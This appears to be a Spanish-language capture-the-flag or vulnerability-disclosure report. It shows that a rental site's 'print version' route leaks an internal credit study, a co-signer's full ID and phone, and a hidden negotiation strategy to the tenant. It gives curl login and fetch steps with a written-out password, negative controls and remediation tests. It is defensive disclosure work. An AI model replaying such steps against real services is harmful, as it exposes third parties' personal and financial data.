# Expediente de arrendamiento: Mirador Vivienda

**Flag:** `VDP{lote6_w12_mgek4twyluq4gn}`

**Resumen**

Mirador Vivienda promete que la copia del arrendatario nunca incluye el estudio interno ni las notas del equipo de validación. Sin embargo, la ruta **`GET /expedientes/EXP-2026-0412/imprimir`** («Versión para imprimir») devuelve al arrendatario autenticado (`laura.cifuentes`) la **hoja interna de estudio** completa, con una sección `7. Estudio y validación` marcada expresamente como «Uso exclusivo del equipo de Mirador Vivienda. No se entrega al arrendatario.», la nota de validación interna, el puntaje de riesgo, el analista, la estrategia de negociación con el propietario y la marca del reto `VDP{lote6_w12_mgek4twyluq4gn}`. Además expone el documento y teléfono completos del codeudor (`C.C. 10.555.471`, `+57 310 555 0187`) y la cuenta del propietario (`PR-0193`), datos que en la vista HTML y en la descarga TXT aparecen ocultos (`C.C. ••.•••.471`, `+57 ••• ••• 0187`). Las tres formas de copia del arrendatario no son la misma vista: `/expedientes/<código>` y `/expedientes/<código>/copia.txt` redactan correctamente, mientras que `/expedientes/<código>/imprimir` renderiza la plantilla interna sin redactar.

**Pasos para reproducir**

Base: `https://47d8d65d2ac9.vpd.do` (máquina del reto de nuestro grupo). Todas las peticiones se envían con la cookie de sesión de la cuenta `laura.cifuentes`.

1. Obtener la cookie de sesión (login con CSRF). Primero `GET /ingresar` para leer el token `_csrf`:

   ```
   curl -sS -c cookies.txt https://47d8d65d2ac9.vpd.do/ingresar -o ingresar.html
   CSRF=$(grep -oE 'name="_csrf" value="[^"]+"' ingresar.html | sed -E 's/.*value="([^"]+)"/\1/')
   curl -sS -i -b cookies.txt -c cookies.txt -X POST https://47d8d65d2ac9.vpd.do/ingresar \
     --data-urlencode "_csrf=$CSRF" \
     --data-urlencode "usuario=laura.cifuentes" \
     --data-urlencode "clave=Mirador-llaves-2026"
   ```

   Respuesta `302` con `location: /solicitudes` y cookie:

   ```
   set-cookie: mirador_sesion=eyJfY3NyZiI6...; Expires=Mon, 21 Dec 2026 17:41:25 GMT; Secure; HttpOnly; Path=/; SameSite=Lax
   ```

2. Listar las solicitudes de la cuenta (`GET /solicitudes`). La cuenta tiene dos expedientes: `EXP-2026-0398` (Retirada) y `EXP-2026-0412` (En estudio). En `/expedientes/EXP-2026-0412` aparecen los enlaces «Versión para imprimir» (`/expedientes/EXP-2026-0412/imprimir`) y «Descargar copia (TXT)» (`/expedientes/EXP-2026-0412/copia.txt`).

3. Solicitar la versión para imprimir del expediente en estudio:

   ```
   curl -sS -i -b cookies.txt https://47d8d65d2ac9.vpd.do/expedientes/EXP-2026-0412/imprimir
   ```

   Respuesta `HTTP/2 200`, `content-type: text/html; charset=utf-8`, `content-length: 9005`. El HTML devuelto contiene la sección interna que jamás debe ver el arrendatario:

   ```html
   <section class="sheet__section sheet__internal" data-section="estudio">
     <h2>7. Estudio y validación</h2>
     <p class="sheet__restricted">Uso exclusivo del equipo de Mirador Vivienda. No se entrega al arrendatario.</p>
     <table class="kv">
       <tr><th scope="row">Analista</th><td>Julián Bolaños Caicedo · Analista de riesgo</td></tr>
       <tr><th scope="row">Puntaje de riesgo</th><td>612 / 900</td></tr>
       <tr><th scope="row">Fecha del estudio</th><td>16 de diciembre de 2026, 4:35 p. m.</td></tr>
     </table>
     <h3>Nota de validación interna</h3>
     <p class="nota-interna" data-field="nota-interna">Consulta a la central de riesgo del codeudor (Hernando Cifuentes Paz, C.C. 10.555.471), autorizada el 11-12: reporte de mora de 60 días con la Cooperativa Sintética del Cauca, pagada en octubre. Puntaje 612/900, por debajo del mínimo del propietario (650).
   Ingresos de la arrendataria verificados por teléfono con Tejidos del Macizo: coinciden con el certificado.
   El propietario (A. Muñoz) aprueba con depósito de dos cánones o un segundo codeudor. Si la arrendataria firma por 18 meses, autoriza bajar el canon a $1.380.000: no ofrecerlo de entrada.
   Decisión sugerida para el comité del 22-12: aprobar condicionado.
   Referencia del estudio para el comité: VDP{lote6_w12_mgek4twyluq4gn}</p>
   </section>
   ```

   La misma página imprime además datos sin redactar en la sección `4. Garantía` y `2. Inmueble`:

   ```html
   <tr><th scope="row">Propietario</th><td>Amparo Muñoz Velasco · cuenta PR-0193</td></tr>
   ...
   <tr><th scope="row">Documento</th><td data-field="codeudor-documento">C.C. 10.555.471</td></tr>
   <tr><th scope="row">Teléfono</th><td data-field="codeudor-telefono">+57 310 555 0187</td></tr>
   ```

4. **Controles negativos** (confirman que la fuga es específica de `/imprimir` y no de la copia del arrendatario):

   - `GET /expedientes/EXP-2026-0412` (vista HTML normal): el codeudor aparece enmascarado (`C.C. ••.•••.471`, `+57 ••• ••• 0187`), no existe `nota-interna`, `VDP{`, `10.555.471`, `PR-0193` ni sección de estudio.
   - `GET /expedientes/EXP-2026-0412/copia.txt` (descarga TXT): tampoco contiene `VDP{`, `nota-interna`, `10.555.471`, `PR-0193` ni «Estudio»; el codeudor sigue enmascarado.
   - `GET /perfil/datos.json`: JSON de datos personales sin nota interna, sin `VDP{` y con el codeudor redactado.
   - `GET /expedientes/EXP-2026-0398/imprimir` (expediente Retirada, sin estudio): devuelve `200` con secciones 1–6 pero **sin** sección `7. Estudio y validación`, sin `nota-interna` y sin `VDP{`. Esto demuestra que la sección interna se inyecta en la plantilla de impresión cuando el expediente está «En estudio», en lugar de aplicarse redacción/rol.
   - `GET /expedientes/EXP-2026-0412/imprimir` sin cookie: responde `302` a `/ingresar?siguiente=/expedientes/EXP-2026-0412/imprimir`; la fuga requiere sesión de arrendatario, pero con la propia cuenta legítima ya es explotable (no hace falta IDOR ni privilegios).

   Comprobación rápida de los controles:

   ```
   for f in exp_EXP-2026-0412.html imp_EXP-2026-0398.html datos.json; do
     grep -oE 'VDP\{[^}]+\}|nota-interna|10\.555\.471|PR-0193' "$f" | sort -u
   done   # sin resultados
   curl -sS -b cookies.txt https://47d8d65d2ac9.vpd.do/expedientes/EXP-2026-0412/copia.txt | \
     grep -oE 'VDP\{[^}]+\}|10\.555\.471|PR-0193'   # sin resultados
   ```

**Impacto**

- **Confidencialidad de datos de terceros (codeudor):** se revelan su documento de identidad completo (`C.C. 10.555.471`) y teléfono completo (`+57 310 555 0187`), cuando la propia ayuda de la aplicación (`/ayuda`) afirma que del codeudor solo se muestran nombre, parentesco y últimas cifras. Es un incumplimiento del deber de información y tratamiento de datos personales (en Colombia, Ley 1581 de 2012 y Decreto 1377 de 2013).
- **Fuga de información crediticia y del estudio interno:** se expone la consulta a central de riesgo del codeudor, mora de 60 días con la Cooperativa Sintética del Cauca, puntaje `612/900` frente al mínimo del propietario (`650`), verificación telefónica de ingresos y la decisión sugerida al comité. Es exactamente la información que Mirador promete «nunca» entregar al arrendatario.
- **Asimetría de información y daño económico al arrendatario y al propietario:** se filtra la estrategia reservada de negociación (`Si la arrendataria firma por 18 meses, autoriza bajar el canon a $1.380.000: no ofrecerlo de entrada`), permitiendo al arrendatario negociar con el precio reservado conocido y condicionar su decisión; además se expone la cuenta interna del propietario (`PR-0193`).
- **Cualquier arrendatario con una solicitud en estudio** puede reproducirlo con un simple `GET` desde la propia interfaz («Versión para imprimir»); no requiere manipular parámetros ni acceso a otras cuentas. La marca del reto (`VDP{lote6_w12_mgek4twyluq4gn}`) queda expuesta en la nota interna.

**Remediación sugerida**

1. **Unificar la fuente de datos de las tres copias del arrendatario.** La ruta `/expedientes/<codigo>/imprimir` debe construir la vista desde el mismo modelo redactado (DTO de «copia del arrendatario») que usan `/expedientes/<codigo>` y `/expedientes/<codigo>/copia.txt`, y la plantilla de impresión no debe contener la sección `sheet__internal` ni el campo `nota-interna`. La sección `7. Estudio y validación` debe eliminarse de la plantilla del arrendatario (y, si se necesita, servirse solo en una ruta interna protegida por rol de validación/administración).
2. **Redacción en el servidor, no en la plantilla.** Aplicar la máscara de datos del codeudor (documento y teléfono, dejando solo 3–4 cifras finales) y omitir propietario/cuenta `PR-0193`, analista, puntaje y notas en el serializador de la vista pública; no depender de CSS ni de que la plantilla «elija» mostrar u ocultar bloques.
3. **Autorización explícita por rol y por propiedad.** Separar rutas de arrendatario y de validación; si existe una impresión interna, exigir rol `validacion`/`admin` y comprobar que el expediente pertenece al ámbito del usuario. Las rutas de arrendatario deben assertar `expediente.arrendatario_id == sesion.usuario_id`.
4. **Pruebas de regresión comprobables.** Añadir tests automáticos para cada expediente del arrendatario que verifiquen sobre `GET /expedientes/<codigo>`, `GET /expedientes/<codigo>/imprimir`, `GET /expedientes/<codigo>/copia.txt` y `GET /perfil/datos.json`:
   - el cuerpo **no** contiene `VDP{`, `nota-interna`, `sheet__internal`, el documento completo del codeudor (`10.555.471`) ni el teléfono completo (`310 555 0187`), ni `PR-0193`;
   - el documento y teléfono del codeudor solo aparecen enmascarados (`•••`);
   - un expediente sin estudio (`Retirada`) no incluye la sección 7, y ninguno de arrendatario la incluye en ningún estado.
   Reproducción de regresión negativa tras el arreglo:

   ```
   curl -sS -b cookies.txt https://<host>/expedientes/EXP-2026-0412/imprimir | \
     grep -E 'VDP\{|nota-interna|sheet__internal|10\.555\.471|310 555 0187|PR-0193' ; test $? -eq 1
   ```

   Debe devolver código 1 (sin coincidencias). Verificar también que `GET /expedientes/EXP-2026-0412/imprimir` sigue mostrando la copia legítima del arrendatario (datos personales, inmueble, documentos, historial) sin la sección interna.

**Referencias**

- Aplicación (máquina del reto): `https://47d8d65d2ac9.vpd.do/`
- Expediente en estudio: `https://47d8d65d2ac9.vpd.do/expedientes/EXP-2026-0412`
- Ruta vulnerable: `https://47d8d65d2ac9.vpd.do/expedientes/EXP-2026-0412/imprimir`
- Copia redactada de referencia: `https://47d8d65d2ac9.vpd.do/expedientes/EXP-2026-0412/copia.txt`
- Ayuda de la aplicación (promesa de confidencialidad): `https://47d8d65d2ac9.vpd.do/ayuda`
- Reto: `https://ctf.vdp.do/vdp/challenges/43`
- Ley 1581 de 2012 (protección de datos personales, Colombia); Decreto 1377 de 2013.
